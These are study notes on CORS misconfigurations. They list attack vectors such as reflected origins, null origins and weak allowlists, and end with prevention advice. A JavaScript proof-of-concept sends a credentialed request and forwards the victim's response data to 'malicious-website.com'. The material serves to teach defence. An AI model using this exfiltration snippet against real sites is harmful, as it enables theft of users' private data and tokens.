# Cross-Origin Resource Sharing (CORS) — Study Notes

**CORS** is a browser mechanism that uses HTTP headers to safely relax the **Same-Origin Policy (SOP)**, allowing controlled cross-origin access to resources.

- **SOP baseline:** Lets a site send cross-origin requests, but blocks reading cross-origin responses.
- **Important limitation:** CORS is **not** a defense against CSRF—misconfigured CORS instead creates cross-domain data-theft flaws.

---

## 1. Common CORS Misconfigurations & Attack Vectors

| Vulnerability / Vector                      | How It Works                                                                                                                                      | Example / Exploitation                                                                                                                                                                                   |
| :------------------------------------------ | :------------------------------------------------------------------------------------------------------------------------------------------------ | :------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- |
| **Reflected `Origin` Header**               | Server blindly echoes any client-supplied `Origin` into `Access-Control-Allow-Origin` alongside `Access-Control-Allow-Credentials: true`.         | Attacker site sends credentialed `XMLHttpRequest` (`withCredentials = true`) and exfiltrates response data (e.g., API keys, CSRF tokens).                                                                |
| **Flawed Origin Allowlist Parsing**         | Weak prefix, suffix, or regex checks match unintended attacker-controlled domains.                                                                | • Ends with `normal-website.com` $\rightarrow$ `hackersnormal-website.com`<br>• Starts with `normal-website.com` $\rightarrow$ `normal-website.com.evil-user.net`                                        |
| **Allowlisted `null` Origin**               | Server sets `Access-Control-Allow-Origin: null` (often with credentials).                                                                         | Browsers send `Origin: null` in sandboxed iframes, cross-origin redirects, serialized data, or `file:` requests—letting an attacker trigger a credentialed `null`-origin request via a sandboxed iframe. |
| **XSS on a Trusted Origin**                 | Even a strict allowlist creates trust; XSS on a trusted subdomain lets an attacker run JS inside that origin to read data from the trusting site. | `https://subdomain.vulnerable-website.com/?xss=<script>...</script>` issues credentialed CORS requests to `vulnerable-website.com`.                                                                      |
| **Breaking TLS via HTTP Origin**            | An HTTPS site trusts a plain `http://` subdomain with `Access-Control-Allow-Credentials: true`.                                                   | A MITM attacker intercepts/injects JS into the plain HTTP subdomain to read sensitive data from the HTTPS origin.                                                                                        |
| **Intranet CORS Without Credentials (`*`)** | Internal/private-IP apps set `Access-Control-Allow-Origin: *` assuming network isolation protects them.                                           | A victim's internal browser visits an external malicious site, which pivots via CORS to read unauthenticated intranet resources.                                                                         |

### Reference Exploit Snippet (Reflected Origin + Credentials)

```javascript
var req = new XMLHttpRequest();
req.onload = reqListener;
req.open("get", "https://vulnerable-website.com/sensitive-victim-data", true);
req.withCredentials = true;
req.send();

function reqListener() {
  location = "//malicious-website.com/log?key=" + this.responseText;
}
```

---

## 2. Preventing CORS-Based Attacks

- **Specify exact trusted origins:** Never dynamically reflect arbitrary `Origin` headers without strict allowlist validation; explicitly define trusted origins in `Access-Control-Allow-Origin`.
- **Never allowlist `null`:** Avoid `Access-Control-Allow-Origin: null`, as sandboxed frames and local/redirected contexts can generate `null` origins.
- **Avoid wildcards (`*`) on internal networks:** Internal browsers can reach external attacker sites, so network perimeter isolation alone does not protect intranet apps.
- **Enforce server-side security controls:** CORS only governs browser read access—always enforce authentication, authorization, and session management server-side.
